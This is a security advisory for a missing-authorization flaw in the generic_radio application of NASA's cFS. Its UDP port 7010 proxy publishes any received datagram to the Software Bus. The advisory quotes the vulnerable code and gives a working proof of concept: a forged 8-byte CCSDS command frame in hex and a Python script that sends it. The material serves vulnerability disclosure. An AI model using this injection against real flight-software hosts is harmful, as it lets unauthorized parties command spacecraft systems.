### Overview

- Vendor : NASA core Flight System (nasa-itc)
- Product : cFS generic_radio application
- Version : commit a77a718 (the affected function is unchanged at the repository HEAD as of 2026-12-26)
- Vulnerability Class : Missing Authorization (CWE-862); Insufficient Verification of Data Authenticity (CWE-345); Improper Input Validation (CWE-20)

### Description

A vulnerability was identified in the generic_radio application of the NASA cFS component collection (nasa-itc/generic_radio, commit a77a718; the affected function is unchanged at the repository HEAD as of 2026-12-26). The application's proxy task receives datagrams on UDP port 7010 and publishes every received datagram to the cFE Software Bus through `CFE_SB_TransmitMsg()` without checking the sender, the message ID, the length, or the format of the data. Any entity that can send a UDP datagram to port 7010 of the host running the flight software can therefore publish arbitrary bus messages, including command messages to which other flight applications subscribe. In the reference cFS integration, a forged 8-byte command message addressed to the spacecraft application's command topic was accepted and executed three times out of three repetitions: the spacecraft application's command counter incremented by exactly one per frame and the application emitted "No-op command" events, while the Software Bus never rejected the frame. A control frame with an invalid command code sent through the same port was rejected downstream by the subscribing application (error counter incremented, command counter unchanged), showing that the subscriber-side format checks do not authenticate the sender and that a syntactically valid but unauthorized command crosses the same path unimpeded. The result applies to the default generic_radio configuration and its UDP 7010 proxy entry point; the demonstrated injection primitive is complete for frames of up to 64 bytes.

### Vulnerability details

`fsw/cfs/platform_inc/generic_radio_platform_cfg.h:30` and `fsw/cfs/src/generic_radio_app.c:191-196` — the proxy socket is configured as a non-blocking IPv4 datagram socket on port 7010 (`GENERIC_RADIO_CFG_UDP_PROX_TO_FSW`), with no source address restriction:

```c
GENERIC_RADIO_AppData.ProxySocket.port_num       = GENERIC_RADIO_CFG_UDP_PROX_TO_FSW;
GENERIC_RADIO_AppData.ProxySocket.ip_address     = GENERIC_RADIO_CFG_FSW_IP;
GENERIC_RADIO_AppData.ProxySocket.address_family = ip_ver_4;
GENERIC_RADIO_AppData.ProxySocket.type           = dgram;
GENERIC_RADIO_AppData.ProxySocket.category       = client;
GENERIC_RADIO_AppData.ProxySocket.block          = false;
```

`fsw/cfs/src/generic_radio_app.c:516-537` — the proxy task receive loop clears a 64-byte buffer, receives one datagram, and publishes the buffer to the Software Bus without any sender, message-ID, length, or format check. The only conditional is the non-blocking retry status; the source comment states the assumption explicitly, and the return value of the publish call is not captured:

```c
        /* Zero read data */
        CFE_PSP_MemSet(read_data, 0x00, GENERIC_RADIO_CFG_PROX_DATA_SIZE);
        bytes = 0;

        /* Read */
        status = socket_recv(&GENERIC_RADIO_AppData.ProxySocket, read_data, sizeof(read_data), &bytes);

        if (status != SOCKET_TRY_AGAIN)
        {
            ...
            /* Publish on software bus assuming all received data is correctly
             * formatted */
            CFE_SB_TransmitMsg((CFE_MSG_Message_t *)read_data, true);
        }
```

Because the published message carries a secondary-header flag, the Software Bus dispatches it as a command message to whichever applications subscribe to the forged message ID, and those applications execute it after their own format validation. The receiving socket is a datagram socket with a 64-byte buffer: datagrams longer than 64 bytes are truncated and their tails are discarded, so the complete injection primitive is limited to frames of at most 64 bytes. No authentication mechanism exists on this path: the message header carries no sender identity and no component between the UDP port and the Software Bus publish checks who sent the data.

### PoC

`poc/poc_noop_frame.bin` — 8 bytes:

```text
18 a9 c0 00 00 01 00 70
```

- bytes 0-1 `18 a9`: CCSDS primary header — telecommand, secondary header flag set, APID 0x0A9 (the spacecraft application's command message ID)
- bytes 2-3 `c0 00`: sequence field
- bytes 4-5 `00 01`: CCSDS length field (8-byte total message)
- bytes 6-7 `00 70`: command code 0x00 (NOOP) and checksum field as transmitted

`poc/poc_invalid_cc_frame.bin` — control input, 8 bytes, identical except command code 0x63 and checksum byte (`18 a9 c0 00 00 01 63 13`).

`poc/send_poc.py`:

```python
#!/usr/bin/env python3
"""Send one raw datagram to the generic_radio UDP proxy port."""

import socket
import sys
from pathlib import Path


def main():
    if len(sys.argv) != 4:
        print("usage: python3 send_poc.py <host> <port> <packet.bin>", file=sys.stderr)
        return 2

    host = sys.argv[1]
    port = int(sys.argv[2])
    packet = Path(sys.argv[3]).read_bytes()
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
        sock.sendto(packet, (host, port))
    print("sent {} bytes to {}:{}".format(len(packet), host, port))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
```

Run:

```bash
python3 send_poc.py <host-running-the-flight-software> 7010 poc/poc_noop_frame.bin
```

Repeat three times, waiting for the spacecraft application housekeeping message between sends.

### Observation

Sending `poc_noop_frame.bin` three times to UDP port 7010 of the host running the flight software: in each repetition the spacecraft application's command counter incremented by exactly one (6→7, 7→8, 8→9) with the error counter unchanged, the Software Bus error counter never changed (the frame was not rejected anywhere on the publish path), and the spacecraft application emitted a "No-op command" event 41-103 ms after each datagram was sent. Sending `poc_invalid_cc_frame.bin` three times through the same port: the command counter did not change, the spacecraft application's error counter incremented by exactly one per frame, and an "Invalid Command" event was emitted per frame — the downstream format validation rejected the malformed command while the unauthorized but valid command in `poc_noop_frame.bin` was executed, confirming that the missing check on this path is sender authorization rather than format validation.

### References

- https://github.com/nasa-itc/generic_radio/tree/a77a718
- https://github.com/nasa/nos3
